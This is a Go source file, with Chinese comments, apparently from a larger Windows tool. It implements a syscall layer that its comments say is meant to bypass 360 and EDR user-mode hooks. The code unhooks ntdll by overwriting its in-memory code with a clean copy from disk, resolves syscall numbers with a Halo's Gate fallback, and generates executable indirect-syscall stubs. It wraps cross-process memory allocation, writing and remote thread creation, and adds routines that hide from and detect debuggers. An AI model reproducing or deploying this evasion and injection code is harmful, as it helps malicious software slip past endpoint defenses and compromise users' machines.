//go:build windows && amd64

package main

// 直接/间接系统调用层（Windows x64）。
//
// 目的：绕开 360、EDR 在**用户态**对 ntdll 的 API 挂钩（inline hook / IAT hook）。
// 360 的主动防御会在宿主进程里注入 DLL 并挂钩 ntdll 的 Nt* 入口；被挂钩的调用
// 会被记录甚至拒绝（例如 0xB4 的 VirtualAllocEx 会返回 Access is denied）。
//
// 实现分三步：
//  1. 从磁盘读一份**干净**的 ntdll.dll，解析导出表拿到各 Nt* 函数的序号（SSN）。
//     内存里的 ntdll 可能被挂钩，但磁盘文件不会——SSN 从干净文件读是可靠的。
//  2. 用干净文件的节数据恢复内存 ntdll 的可执行节（unhook），让普通 Win32 调用
//     也走回原始代码；
//  3. 生成「间接系统调用」跳板：mov r10,rcx; mov eax,SSN; jmp/call ntdll 里的
//     syscall 指令。这样 syscall 指令本身仍位于 ntdll（逃过“非模块内 syscall”
//     类检测），而用户态 hook 完全不被执行。
//
// 只在 windows/amd64 编译；其余平台走兼容实现（见 stealth_windows_other.go）。
//
// 可靠性约束：
//   - 所有失败都必须可降级：SSN 解析不到 / 分配跳板失败 → 调用方退回普通 API；
//   - 不改变任何系统全局状态，只在自身进程内改页保护并恢复。

import (
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"sync"
	"syscall"
	"time"
	"unsafe"
)

// 进程/线程访问权限与内存常量（Platform SDK 取值）。
const (
	ntMemCommit            = 0x00001000
	ntMemReserve           = 0x00002000
	ntMemRelease           = 0x00008000
	ntPageNoAccess         = 0x01
	ntPageReadOnly         = 0x02
	ntPageReadWrite        = 0x04
	ntPageExecute          = 0x10
	ntPageExecuteRead      = 0x20
	ntPageExecuteReadWrite = 0x40
	ntPageExecuteWriteCopy = 0x80

	ntFileStandardInformation          = 5
	ntSystemProcessInformation         = 5
	ntSystemExtendedProcessInformation = 57

	ntThreadHideFromDebugger = 0x11

	ntProcessDebugPort         = 7
	ntProcessDebugObjectHandle = 30
	ntProcessDebugFlags        = 31

	ntCurrentProcessPseudo = ^uintptr(0) // -1
	ntCurrentThreadPseudo  = ^uintptr(1) // -2

	ntStatusInfoLengthMismatch = 0xC0000004
	ntStatusBufferOverflow     = 0x80000005
)

// ntUnicodeString 是 NT 的 UNICODE_STRING（x64 布局）。
type ntUnicodeString struct {
	Length        uint16
	MaximumLength uint16
	_             uint32
	Buffer        uintptr
}

// ntObjectAttributes 是 OBJECT_ATTRIBUTES（x64：长度 0x30）。
type ntObjectAttributes struct {
	Length                   uint32
	_                        uint32
	RootDirectory            uintptr
	ObjectName               uintptr
	Attributes               uint32
	_                        uint32
	SecurityDescriptor       uintptr
	SecurityQualityOfService uintptr
}

// ntClientID 是 CLIENT_ID。
type ntClientID struct {
	UniqueProcess uintptr
	UniqueThread  uintptr
}

func newNtObjectAttributes() *ntObjectAttributes {
	return &ntObjectAttributes{Length: uint32(unsafe.Sizeof(ntObjectAttributes{}))}
}

// peSectionInfo 是从 PE 文件解析出的节信息（用于 unhook 与 SSN 定位）。
type peSectionInfo struct {
	name    string
	va      uint32
	vsize   uint32
	rawPtr  uint32
	rawSize uint32
	chars   uint32
}

// peFileInfo 是只读解析结果（自建解析，不依赖 debug/pe，避免额外分配与错误面）。
type peFileInfo struct {
	data        []byte
	imageBase   uint64
	sizeOfImage uint32
	sizeOfHdrs  uint32
	entryRVA    uint32
	sections    []peSectionInfo
	exportRVA   uint32
	exportSize  uint32
	// funcRVAs 是导出函数名 → RVA（只保留本次需要的样子：全部导出都收下）。
	funcRVAs map[string]uint32
	// ntExports 是名字以 Nt 开头的导出，按 RVA 升序（Halo's Gate 兜底用）。
	ntExports []ntExport
}

type ntExport struct {
	name string
	rva  uint32
}

// parsePEImage 解析一份 PE32+ 文件。
func parsePEImage(data []byte) (*peFileInfo, error) {
	if len(data) < 0x40 || data[0] != 'M' || data[1] != 'Z' {
		return nil, errors.New("不是 PE 文件")
	}
	lfanew := int(binary.LittleEndian.Uint32(data[0x3C:]))
	if lfanew <= 0 || lfanew+24 > len(data) {
		return nil, errors.New("PE 头越界")
	}
	if string(data[lfanew:lfanew+4]) != "PE\x00\x00" {
		return nil, errors.New("PE 签名不符")
	}
	fh := lfanew + 4
	numSections := int(binary.LittleEndian.Uint16(data[fh+2:]))
	optSize := int(binary.LittleEndian.Uint16(data[fh+16:]))
	opt := fh + 20
	if opt+optSize > len(data) || optSize < 0x70 {
		return nil, errors.New("可选头越界")
	}
	if binary.LittleEndian.Uint16(data[opt:]) != 0x20b {
		return nil, errors.New("只支持 PE32+（x64）")
	}
	p := &peFileInfo{
		data:        data,
		imageBase:   binary.LittleEndian.Uint64(data[opt+0x18:]),
		entryRVA:    binary.LittleEndian.Uint32(data[opt+0x10:]),
		sizeOfImage: binary.LittleEndian.Uint32(data[opt+0x38:]),
		sizeOfHdrs:  binary.LittleEndian.Uint32(data[opt+0x3C:]),
		funcRVAs:    map[string]uint32{},
	}
	numDirs := int(binary.LittleEndian.Uint32(data[opt+0x6C:]))
	dd := opt + 0x70
	if numDirs > 0 && dd+8 <= opt+optSize {
		p.exportRVA = binary.LittleEndian.Uint32(data[dd:])
		p.exportSize = binary.LittleEndian.Uint32(data[dd+4:])
	}
	secTab := opt + optSize
	for i := 0; i < numSections; i++ {
		off := secTab + i*40
		if off+40 > len(data) {
			return nil, errors.New("节表越界")
		}
		var name [8]byte
		copy(name[:], data[off:off+8])
		sec := peSectionInfo{
			name:    trimSectionName(name),
			vsize:   binary.LittleEndian.Uint32(data[off+8:]),
			va:      binary.LittleEndian.Uint32(data[off+12:]),
			rawSize: binary.LittleEndian.Uint32(data[off+16:]),
			rawPtr:  binary.LittleEndian.Uint32(data[off+20:]),
			chars:   binary.LittleEndian.Uint32(data[off+36:]),
		}
		p.sections = append(p.sections, sec)
	}
	if p.exportRVA != 0 && p.exportSize != 0 {
		_ = p.parseExports()
	}
	return p, nil
}

// trimSectionName 去掉节名里的 NUL 与空白。
func trimSectionName(raw [8]byte) string {
	end := 8
	for i := 0; i < 8; i++ {
		if raw[i] == 0 {
			end = i
			break
		}
	}
	return string(raw[:end])
}

// rvaToOffset 把 RVA 换算成文件偏移。
func (p *peFileInfo) rvaToOffset(rva uint32) (uint32, bool) {
	for i := range p.sections {
		s := &p.sections[i]
		if rva >= s.va && rva < s.va+s.vsize {
			delta := rva - s.va
			if delta >= s.rawSize {
				return 0, false
			}
			return s.rawPtr + delta, true
		}
	}
	if rva < p.sizeOfHdrs && rva < uint32(len(p.data)) {
		return rva, true
	}
	return 0, false
}

// readRVA 读 RVA 处的 n 个字节。
func (p *peFileInfo) readRVA(rva uint32, n int) ([]byte, bool) {
	off, ok := p.rvaToOffset(rva)
	if !ok || int(off)+n > len(p.data) {
		return nil, false
	}
	return p.data[off : off+uint32(n)], true
}

// parseExports 解析导出表，填充 funcRVAs 与 ntExports。
func (p *peFileInfo) parseExports() error {
	hdr, ok := p.readRVA(p.exportRVA, 40)
	if !ok {
		return errors.New("导出表越界")
	}
	numNames := binary.LittleEndian.Uint32(hdr[24:])
	addrFuncs := binary.LittleEndian.Uint32(hdr[28:])
	addrNames := binary.LittleEndian.Uint32(hdr[32:])
	addrOrds := binary.LittleEndian.Uint32(hdr[36:])
	// 上限保护：损坏的导出表不应让我们遍历百万次。
	if numNames > 100000 {
		return errors.New("导出表条目异常")
	}
	for i := uint32(0); i < numNames; i++ {
		nameRVA, ok := p.readU32(addrNames + i*4)
		if !ok {
			continue
		}
		rawName, ok := p.readCString(nameRVA)
		if !ok || rawName == "" {
			continue
		}
		ord, ok := p.readU16(addrOrds + i*2)
		if !ok {
			continue
		}
		fnRVA, ok := p.readU32(addrFuncs + uint32(ord)*4)
		if !ok || fnRVA == 0 {
			continue
		}
		p.funcRVAs[rawName] = fnRVA
		if len(rawName) > 2 && rawName[0] == 'N' && rawName[1] == 't' {
			p.ntExports = append(p.ntExports, ntExport{name: rawName, rva: fnRVA})
		}
	}
	sort.Slice(p.ntExports, func(i, j int) bool { return p.ntExports[i].rva < p.ntExports[j].rva })
	return nil
}

func (p *peFileInfo) readU32(rva uint32) (uint32, bool) {
	b, ok := p.readRVA(rva, 4)
	if !ok {
		return 0, false
	}
	return binary.LittleEndian.Uint32(b), true
}

func (p *peFileInfo) readU16(rva uint32) (uint16, bool) {
	b, ok := p.readRVA(rva, 2)
	if !ok {
		return 0, false
	}
	return binary.LittleEndian.Uint16(b), true
}

func (p *peFileInfo) readCString(rva uint32) (string, bool) {
	off, ok := p.rvaToOffset(rva)
	if !ok {
		return "", false
	}
	end := int(off)
	for end < len(p.data) && end-int(off) < 512 && p.data[end] != 0 {
		end++
	}
	if end >= len(p.data) || p.data[end] != 0 {
		return "", false
	}
	return string(p.data[off:end]), true
}

// ntLayer 是本进程的 Nt 直接调用层状态。
type ntLayer struct {
	ready bool
	err   error
	// clean 是磁盘上的干净 ntdll.dll 字节。
	clean *peFileInfo
	// imageBase 是内存 ntdll 基址。
	imageBase uintptr
	// gadget 是 ntdll 内 syscall;ret 指令的地址（间接调用用；0 表示用直接 syscall）。
	gadget uintptr
	// pool 是跳板内存（RWX→RX），stubCache 是 函数名→跳板地址。
	pool      unsafe.Pointer
	poolUsed  uintptr
	poolSize  uintptr
	stubCache map[string]uintptr
	// 统计：unhook 恢复的字节数、失败原因（供日志/自检使用）。
	unhookPatched int
}

var (
	ntL        ntLayer
	ntLOnce    sync.Once
	ntKernel32 = syscall.NewLazyDLL("kernel32.dll")
	ntdllDLL   = syscall.NewLazyDLL("ntdll.dll")

	ntProcVirtualAlloc   = ntKernel32.NewProc("VirtualAlloc")
	ntProcVirtualProtect = ntKernel32.NewProc("VirtualProtect")
	ntProcVirtualQuery   = ntKernel32.NewProc("VirtualQuery")
	ntProcFlushCache     = ntKernel32.NewProc("FlushInstructionCache")
	ntProcGetModule      = ntKernel32.NewProc("GetModuleHandleW")
	ntProcGetCurrentPID  = ntKernel32.NewProc("GetCurrentProcessId")
	ntProcGetCurrentTID  = ntKernel32.NewProc("GetCurrentThreadId")

	// 引导阶段用的 ntdll 原生入口（此时 ntdll 已 unhook，直接用是安全的）。
	ntNativeAlloc = ntdllDLL.NewProc("NtAllocateVirtualMemory")
)

// ntInit 初始化 Nt 层：读干净 ntdll → unhook → 定位 syscall gadget。
//
// 幂等；任何一步失败都只降级（ready=false），不会 panic、不会退出进程。
func ntInit() {
	ntLOnce.Do(func() {
		clean, err := loadCleanNTDLL()
		if err != nil {
			ntL.err = err
			return
		}
		ntL.clean = clean
		ntL.imageBase = ntdllDLL.Handle()
		if ntL.imageBase == 0 {
			ntL.err = errors.New("取不到 ntdll 基址")
			return
		}
		ntL.stubCache = map[string]uintptr{}
		ntL.unhookPatched = unhookNTDLL(clean, ntL.imageBase)
		ntL.gadget = findSyscallGadget(clean, ntL.imageBase)
		if ntL.gadget == 0 {
			// 找不到 gadget 也还能用直接 syscall 跳板（见 buildSyscallStub）。
			ntL.err = nil
		}
		ntL.ready = true
	})
}

// loadCleanNTDLL 读取磁盘上的 ntdll.dll 并解析。
func loadCleanNTDLL() (*peFileInfo, error) {
	path := filepath.Join(systemRootDir(), "System32", "ntdll.dll")
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("读取干净 ntdll 失败：%w", err)
	}
	return parsePEImage(raw)
}

// systemRootDir 返回系统根目录。
func systemRootDir() string {
	if root := os.Getenv("SystemRoot"); root != "" {
		return root
	}
	return `C:\Windows`
}

// unhookNTDLL 用干净文件的可执行节恢复内存 ntdll，返回被改动的字节数。
//
// 只恢复 IMAGE_SCN_MEM_EXECUTE 的节：用户态 hook 都落在代码节；数据节里可能有
// 进程私有状态（例如加载器写入的内容），不去动它。
func unhookNTDLL(clean *peFileInfo, imageBase uintptr) (patched int) {
	const imageScnMemExecute = 0x20000000
	for i := range clean.sections {
		s := &clean.sections[i]
		if s.chars&imageScnMemExecute == 0 {
			continue
		}
		copyLen := s.vsize
		if copyLen > s.rawSize {
			copyLen = s.rawSize
		}
		if copyLen == 0 || s.rawPtr == 0 {
			continue
		}
		if int(s.rawPtr)+int(copyLen) > len(clean.data) {
			continue
		}
		dst := unsafe.Add(unsafe.Pointer(imageBase), uintptr(s.va))
		src := clean.data[s.rawPtr : s.rawPtr+copyLen]
		cur := unsafe.Slice((*byte)(dst), copyLen)
		var oldProtect uint32
		ok, _, _ := ntProcVirtualProtect.Call(imageBase+uintptr(s.va), uintptr(copyLen), ntPageExecuteReadWrite,
			uintptr(unsafe.Pointer(&oldProtect)))
		if ok == 0 {
			continue
		}
		for j := range cur {
			if cur[j] != src[j] {
				patched++
			}
		}
		copy(cur, src)
		ntProcVirtualProtect.Call(imageBase+uintptr(s.va), uintptr(copyLen), uintptr(oldProtect),
			uintptr(unsafe.Pointer(&oldProtect)))
	}
	if patched > 0 {
		ntProcFlushCache.Call(ntCurrentProcessPseudo, imageBase, uintptr(clean.sizeOfImage))
	}
	return patched
}

// findSyscallGadget 在 ntdll 代码节里找一条 `syscall; ret` 指令，返回其内存地址。
//
// 用磁盘干净文件定位 RVA，再换算成内存地址：内存里即使函数头被 hook，函数体
// 的 syscall 指令仍在原处（hook 只改入口的几条指令）。
func findSyscallGadget(clean *peFileInfo, imageBase uintptr) uintptr {
	const imageScnMemExecute = 0x20000000
	for i := range clean.sections {
		s := &clean.sections[i]
		if s.chars&imageScnMemExecute == 0 {
			continue
		}
		if int(s.rawPtr)+int(s.rawSize) > len(clean.data) || s.rawSize < 4 {
			continue
		}
		sec := clean.data[s.rawPtr : s.rawPtr+s.rawSize]
		for j := 0; j+3 <= len(sec); j++ {
			if sec[j] == 0x0F && sec[j+1] == 0x05 && sec[j+2] == 0xC3 {
				return imageBase + uintptr(s.va) + uintptr(j)
			}
		}
	}
	return 0
}

// ntSSN 返回某 ntdll 导出的系统调用号（从磁盘干净文件读）。
//
// 先按标准 prologue 解析（4C 8B D1 B8 <u32>）；解析失败时用 Halo's Gate 思路：
// 同一颗 ntdll 里 Nt* 导出按 RVA 升序排列，相邻导出的 SSN 也相邻——找一个能
// 解析的邻居反推。
func ntSSN(name string) (uint32, bool) {
	if ntL.clean == nil {
		return 0, false
	}
	rva, ok := ntL.clean.funcRVAs[name]
	if !ok {
		return 0, false
	}
	if ssn, ok := ssnAtRVA(ntL.clean, rva); ok {
		return ssn, true
	}
	// Halo's Gate：在按 RVA 升序的 Nt* 导出里找左右邻居。
	idx := -1
	for i := range ntL.clean.ntExports {
		if ntL.clean.ntExports[i].name == name {
			idx = i
			break
		}
	}
	if idx < 0 {
		return 0, false
	}
	for d := 1; d < 200; d++ {
		if idx-d >= 0 {
			if ssn, ok := ssnAtRVA(ntL.clean, ntL.clean.ntExports[idx-d].rva); ok {
				return ssn + uint32(d), true
			}
		}
		if idx+d < len(ntL.clean.ntExports) {
			if ssn, ok := ssnAtRVA(ntL.clean, ntL.clean.ntExports[idx+d].rva); ok {
				return ssn - uint32(d), true
			}
		}
	}
	return 0, false
}

// ssnAtRVA 从 RVA 处的函数入口解析 SSN。
func ssnAtRVA(clean *peFileInfo, rva uint32) (uint32, bool) {
	b, ok := clean.readRVA(rva, 16)
	if !ok {
		return 0, false
	}
	for i := 0; i+8 <= len(b); i++ {
		if b[i] == 0x4C && b[i+1] == 0x8B && b[i+2] == 0xD1 && b[i+3] == 0xB8 {
			return binary.LittleEndian.Uint32(b[i+4 : i+8]), true
		}
	}
	return 0, false
}

// buildSyscallStub 生成一个间接系统调用跳板：
//
//	mov r10, rcx        ; 4C 8B D1
//	mov eax, SSN        ; B8 <ssn>
//	mov r11, <gadget>   ; 49 BB <gadget>
//	jmp r11             ; 41 FF E3
//
// gadget 为 0 时退化成直接 syscall（B8 <ssn> 0F 05 C3），不带 ntdll 依赖。
func buildSyscallStub(ssn uint32, gadget uintptr) []byte {
	buf := make([]byte, 0, 32)
	buf = append(buf, 0x4C, 0x8B, 0xD1) // mov r10, rcx
	buf = append(buf, 0xB8)
	var tmp [8]byte
	binary.LittleEndian.PutUint32(tmp[:4], ssn)
	buf = append(buf, tmp[:4]...)
	if gadget != 0 {
		buf = append(buf, 0x49, 0xBB) // mov r11, imm64
		binary.LittleEndian.PutUint64(tmp[:], uint64(gadget))
		buf = append(buf, tmp[:]...)
		buf = append(buf, 0x41, 0xFF, 0xE3) // jmp r11
	} else {
		buf = append(buf, 0x0F, 0x05, 0xC3) // syscall; ret
	}
	return buf
}

// ntWriteCode 把机器码写进跳板池并返回可执行地址。
func (n *ntLayer) writeStub(code []byte) (uintptr, error) {
	const align = 32
	need := (uintptr(len(code)) + align - 1) &^ (align - 1)
	if n.pool == nil {
		size := uintptr(0x10000) // 256 个跳板，足够
		mem, _, _ := ntProcVirtualAlloc.Call(0, size, ntMemCommit|ntMemReserve, ntPageReadWrite)
		if mem == 0 {
			return 0, errors.New("跳板池分配失败")
		}
		n.pool = unsafe.Pointer(mem)
		n.poolSize = size
	}
	if n.poolUsed+need > n.poolSize {
		return 0, errors.New("跳板池已满")
	}
	dst := unsafe.Add(n.pool, n.poolUsed)
	slice := unsafe.Slice((*byte)(dst), len(code))
	copy(slice, code)
	var old uint32
	ntProcVirtualProtect.Call(uintptr(n.pool)+n.poolUsed, need, ntPageExecuteReadWrite,
		uintptr(unsafe.Pointer(&old)))
	addr := uintptr(n.pool) + n.poolUsed
	n.poolUsed += need
	return addr, nil
}

// ntStub 返回某函数的跳板地址（首次使用时生成）。
func ntStub(name string) (uintptr, error) {
	ntInit()
	if !ntL.ready {
		if ntL.err != nil {
			return 0, ntL.err
		}
		return 0, errors.New("Nt 层不可用")
	}
	if addr, ok := ntL.stubCache[name]; ok {
		return addr, nil
	}
	ssn, ok := ntSSN(name)
	if !ok {
		return 0, fmt.Errorf("解析 %s 的 SSN 失败", name)
	}
	code := buildSyscallStub(ssn, ntL.gadget)
	addr, err := ntL.writeStub(code)
	if err != nil {
		return 0, err
	}
	ntL.stubCache[name] = addr
	return addr, nil
}

// ntCall 通过间接系统调用跳板调用 ntdll 的 Nt* 函数。
//
// 返回值是 NTSTATUS（rax）。调用本身失败（跳板不可用）时返回 err。
func ntCall(name string, args ...uintptr) (uintptr, error) {
	stub, err := ntStub(name)
	if err != nil {
		return 0, err
	}
	r, _, _ := syscall.SyscallN(stub, args...)
	return r, nil
}

// ntStatusErr 把 NTSTATUS 转成 error（成功返回 nil）。
func ntStatusErr(status uintptr) error {
	if int32(status) >= 0 {
		return nil
	}
	return fmt.Errorf("NTSTATUS 0x%08X", uint32(status))
}

// ntAvailable 报告 Nt 层是否可用。
func ntAvailable() bool {
	ntInit()
	return ntL.ready
}

// ntUnhookReport 返回 unhook 统计（自检日志用）。
func ntUnhookReport() (patched int, err error) {
	ntInit()
	return ntL.unhookPatched, ntL.err
}

// ---- 具体 Nt 封装 ----

// ntOpenProcess 打开进程（NtOpenProcess）。
func ntOpenProcess(pid uint32, access uint32) (syscall.Handle, error) {
	var h uintptr
	oa := newNtObjectAttributes()
	cid := ntClientID{UniqueProcess: uintptr(pid)}
	status, err := ntCall("NtOpenProcess", uintptr(unsafe.Pointer(&h)), uintptr(access),
		uintptr(unsafe.Pointer(oa)), uintptr(unsafe.Pointer(&cid)))
	if err != nil {
		return 0, err
	}
	if stErr := ntStatusErr(status); stErr != nil {
		return 0, stErr
	}
	return syscall.Handle(h), nil
}

// ntOpenThread 打开线程（NtOpenThread）。
func ntOpenThread(tid uint32, access uint32) (syscall.Handle, error) {
	var h uintptr
	oa := newNtObjectAttributes()
	pidVal, _, _ := ntProcGetCurrentPID.Call()
	cid := ntClientID{UniqueProcess: pidVal, UniqueThread: uintptr(tid)}
	status, err := ntCall("NtOpenThread", uintptr(unsafe.Pointer(&h)), uintptr(access),
		uintptr(unsafe.Pointer(oa)), uintptr(unsafe.Pointer(&cid)))
	if err != nil {
		return 0, err
	}
	if stErr := ntStatusErr(status); stErr != nil {
		return 0, stErr
	}
	return syscall.Handle(h), nil
}

// ntClose 关闭句柄（NtClose）。
func ntClose(h syscall.Handle) {
	if _, err := ntCall("NtClose", uintptr(h)); err != nil {
		_ = syscall.CloseHandle(h)
	}
}

// ntAllocateVirtualMemory 在指定进程内申请内存。
func ntAllocateVirtualMemory(h syscall.Handle, base *uintptr, size *uintptr, allocType, protect uint32) error {
	var zeroBits uintptr
	status, err := ntCall("NtAllocateVirtualMemory", uintptr(h), uintptr(unsafe.Pointer(base)),
		zeroBits, uintptr(unsafe.Pointer(size)), uintptr(allocType), uintptr(protect))
	if err != nil {
		return err
	}
	return ntStatusErr(status)
}

// ntProtectVirtualMemory 修改内存保护属性。
func ntProtectVirtualMemory(h syscall.Handle, base *uintptr, size *uintptr, protect uint32, old *uint32) error {
	var oldVal uint32
	if old == nil {
		old = &oldVal
	}
	status, err := ntCall("NtProtectVirtualMemory", uintptr(h), uintptr(unsafe.Pointer(base)),
		uintptr(unsafe.Pointer(size)), uintptr(protect), uintptr(unsafe.Pointer(old)))
	if err != nil {
		return err
	}
	return ntStatusErr(status)
}

// ntWriteVirtualMemory 写目标进程内存。
func ntWriteVirtualMemory(h syscall.Handle, base uintptr, data []byte) error {
	if len(data) == 0 {
		return nil
	}
	var written uintptr
	status, err := ntCall("NtWriteVirtualMemory", uintptr(h), base,
		uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)), uintptr(unsafe.Pointer(&written)))
	if err != nil {
		return err
	}
	if stErr := ntStatusErr(status); stErr != nil {
		return stErr
	}
	if written != uintptr(len(data)) {
		return fmt.Errorf("写入不完整：%d/%d", written, len(data))
	}
	return nil
}

// ntReadVirtualMemory 读目标进程内存。
func ntReadVirtualMemory(h syscall.Handle, base uintptr, buf []byte) error {
	if len(buf) == 0 {
		return nil
	}
	var read uintptr
	status, err := ntCall("NtReadVirtualMemory", uintptr(h), base,
		uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)), uintptr(unsafe.Pointer(&read)))
	if err != nil {
		return err
	}
	return ntStatusErr(status)
}

// ntFreeVirtualMemory 释放目标进程内存。
func ntFreeVirtualMemory(h syscall.Handle, base uintptr, size uintptr, freeType uint32) error {
	addr := base
	sz := size
	status, err := ntCall("NtFreeVirtualMemory", uintptr(h), uintptr(unsafe.Pointer(&addr)),
		uintptr(unsafe.Pointer(&sz)), uintptr(freeType))
	if err != nil {
		return err
	}
	return ntStatusErr(status)
}

// ntCreateThreadEx 在目标进程内创建线程。
func ntCreateThreadEx(h syscall.Handle, entry uintptr, access uint32) (syscall.Handle, error) {
	var th uintptr
	status, err := ntCall("NtCreateThreadEx", uintptr(unsafe.Pointer(&th)), uintptr(access), 0,
		uintptr(h), entry, 0, 0, 0, 0, 0, 0)
	if err != nil {
		return 0, err
	}
	if stErr := ntStatusErr(status); stErr != nil {
		return 0, stErr
	}
	return syscall.Handle(th), nil
}

// ntSuspendThread / ntResumeThread 挂起与恢复线程。
func ntSuspendThread(h syscall.Handle) error {
	var prev uint32
	status, err := ntCall("NtSuspendThread", uintptr(h), uintptr(unsafe.Pointer(&prev)))
	if err != nil {
		return err
	}
	return ntStatusErr(status)
}

func ntResumeThread(h syscall.Handle) error {
	var prev uint32
	status, err := ntCall("NtResumeThread", uintptr(h), uintptr(unsafe.Pointer(&prev)))
	if err != nil {
		return err
	}
	return ntStatusErr(status)
}

// ntDelayExecution 用 NtDelayExecution 睡眠（相对时长，100ns 为单位）。
func ntDelayExecution(d time.Duration) {
	if d <= 0 {
		return
	}
	li := int64(-(d.Nanoseconds() / 100))
	if _, err := ntCall("NtDelayExecution", 0, uintptr(unsafe.Pointer(&li))); err != nil {
		time.Sleep(d)
	}
}

// ntQueryInformationProcess 调 NtQueryInformationProcess。
func ntQueryInformationProcess(h syscall.Handle, class uint32, info unsafe.Pointer, size uint32) (uint32, error) {
	var retLen uint32
	status, err := ntCall("NtQueryInformationProcess", uintptr(h), uintptr(class),
		uintptr(info), uintptr(size), uintptr(unsafe.Pointer(&retLen)))
	if err != nil {
		return 0, err
	}
	if stErr := ntStatusErr(status); stErr != nil {
		return retLen, stErr
	}
	return retLen, nil
}

// ntSetInformationThread 调 NtSetInformationThread。
func ntSetInformationThread(h syscall.Handle, class uint32, info unsafe.Pointer, size uint32) error {
	status, err := ntCall("NtSetInformationThread", uintptr(h), uintptr(class),
		uintptr(info), uintptr(size))
	if err != nil {
		return err
	}
	return ntStatusErr(status)
}

// ntQuerySystemInformation 调 NtQuerySystemInformation；缓冲区不够时按返回长度扩容重试。
func ntQuerySystemInformation(class uint32, initialSize uint32) ([]byte, error) {
	size := initialSize
	if size < 1<<20 {
		size = 1 << 20
	}
	for attempt := 0; attempt < 8; attempt++ {
		buf := make([]byte, size)
		var retLen uint32
		status, err := ntCall("NtQuerySystemInformation", uintptr(class),
			uintptr(unsafe.Pointer(&buf[0])), uintptr(size), uintptr(unsafe.Pointer(&retLen)))
		if err != nil {
			return nil, err
		}
		code := int32(status)
		if code >= 0 {
			return buf, nil
		}
		if uint32(code) == ntStatusInfoLengthMismatch || uint32(code) == ntStatusBufferOverflow {
			if retLen <= size {
				retLen = size * 2
			}
			size = retLen + 0x10000
			if size > 64<<20 {
				return nil, errors.New("系统信息缓冲区需求过大")
			}
			continue
		}
		return nil, fmt.Errorf("NtQuerySystemInformation 失败：0x%08X", uint32(code))
	}
	return nil, errors.New("NtQuerySystemInformation 重试次数耗尽")
}

// ---- 自检/防调试 ----

// hideCurrentThreadFromDebugger 让调试器无法附加当前线程（NtSetInformationThread）。
func hideCurrentThreadFromDebugger() {
	_ = ntSetInformationThread(syscall.Handle(ntCurrentThreadPseudo), ntThreadHideFromDebugger, nil, 0)
}

// debuggerAttached 用 NtQueryInformationProcess 检查调试端口/调试标志。
//
// 只用于启动期决策与自检日志：命中时不退出进程，避免误杀正常环境。
func debuggerAttached() bool {
	var port uintptr
	if _, err := ntQueryInformationProcess(syscall.Handle(ntCurrentProcessPseudo), ntProcessDebugPort, unsafe.Pointer(&port), uint32(unsafe.Sizeof(port))); err == nil && port != 0 {
		return true
	}
	var flags uint32
	if _, err := ntQueryInformationProcess(syscall.Handle(ntCurrentProcessPseudo), ntProcessDebugFlags, unsafe.Pointer(&flags), uint32(unsafe.Sizeof(flags))); err == nil && flags == 0 {
		return true
	}
	var obj uintptr
	if _, err := ntQueryInformationProcess(syscall.Handle(ntCurrentProcessPseudo), ntProcessDebugObjectHandle, unsafe.Pointer(&obj), uint32(unsafe.Sizeof(obj))); err == nil && obj != 0 {
		return true
	}
	return false
}
